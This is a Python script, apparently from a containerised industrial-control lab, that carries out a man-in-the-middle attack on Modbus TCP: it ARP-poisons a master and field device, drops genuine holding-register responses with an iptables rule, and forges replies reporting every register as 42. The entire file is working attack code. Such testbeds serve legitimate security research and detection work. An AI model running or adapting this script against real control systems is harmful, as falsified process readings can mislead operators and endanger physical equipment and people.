"""
Rogue Interloper (B14) modification attack.

ARP-poisons master and field device, intercepts response to READ HOLDING REGISTERS
and changes values before forwarding.

Needs root, NET_RAW and NET_ADMIN capabilities from the docker compose file.
"""
import signal
import subprocess
from datetime import datetime

from scapy.all import IP, TCP, Ether, Raw, sendp, sniff

from mitm_common import ArpSpoofer, decode_holding_registers, decode_modbus_tcp, get_default_iface

SERVER_IP = "172.28.0.10"   # modbus-server (field device)
MASTER_IP = "172.28.0.11"   # modbus-master (legitimate client)
MODBUS_PORT = 502

READ_HOLDING_REGISTERS = 3
FAKE_VALUE = 42  

DROP_RULE = ["-p", "tcp", "-s", SERVER_IP, "--sport", str(MODBUS_PORT), "-d", MASTER_IP, "-j", "DROP"]


def block_responses():
    # drop the genuine responses
    subprocess.run(["iptables", "-I", "FORWARD", *DROP_RULE], check=True)


def unblock_responses():
    subprocess.run(["iptables", "-D", "FORWARD", *DROP_RULE], check=False)


def build_tampered_data(data):
    byte_count = data[0]
    registers = decode_holding_registers(data)
    return bytes([byte_count]) + b"".join(FAKE_VALUE.to_bytes(2, "big") for _ in registers)


def handle_response(pkt, iface, master_mac):
    if not (pkt.haslayer(IP) and pkt.haslayer(TCP) and pkt.haslayer(Raw)):
        return
    if pkt[IP].src != SERVER_IP or pkt[IP].dst != MASTER_IP or pkt[TCP].sport != MODBUS_PORT:
        return  # only react to responses (server -> master); these get dropped by iptables

    raw = bytes(pkt[Raw].load)
    decoded = decode_modbus_tcp(raw)
    if decoded is None or decoded["function_code"] != READ_HOLDING_REGISTERS:
        return

    header = raw[:8]  # MBAP header (transaction id, protocol id, length, unit id) + function code
    tampered_payload = header + build_tampered_data(decoded["data"])

    forged = (
        Ether(dst=master_mac)
        / IP(src=SERVER_IP, dst=MASTER_IP)
        / TCP(sport=MODBUS_PORT, dport=pkt[TCP].dport, flags="PA", seq=pkt[TCP].seq, ack=pkt[TCP].ack)
        / Raw(load=tampered_payload)
    )
    sendp(forged, iface=iface, verbose=False)

    timestamp = datetime.now().isoformat(timespec="seconds")
    original = decode_holding_registers(decoded["data"])
    print(f"[{timestamp}] tampered response to master:{pkt[TCP].dport}: {original} -> forged as all {FAKE_VALUE}")


def _raise_keyboard_interrupt(signum, frame):
    raise KeyboardInterrupt


def main():
    # restore defaults after interrupt
    signal.signal(signal.SIGTERM, _raise_keyboard_interrupt)

    iface = get_default_iface()
    timestamp = datetime.now().isoformat(timespec="seconds")
    print(f"[{timestamp}] Starting MITM modification attack: ARP-poisoning (master {MASTER_IP} <-> field device {SERVER_IP})")

    with ArpSpoofer(MASTER_IP, SERVER_IP, iface=iface) as mitm:
        block_responses()
        print(f"[{timestamp}] blocking genuine field device responses, forging tampered ones instead")
        try:
            sniff(
                iface=iface,
                filter=f"tcp port {MODBUS_PORT}",
                prn=lambda pkt: handle_response(pkt, iface, mitm.host_a_mac),
                store=False,
            )
        except KeyboardInterrupt:
            pass
        finally:
            unblock_responses()


if __name__ == "__main__":
    main()
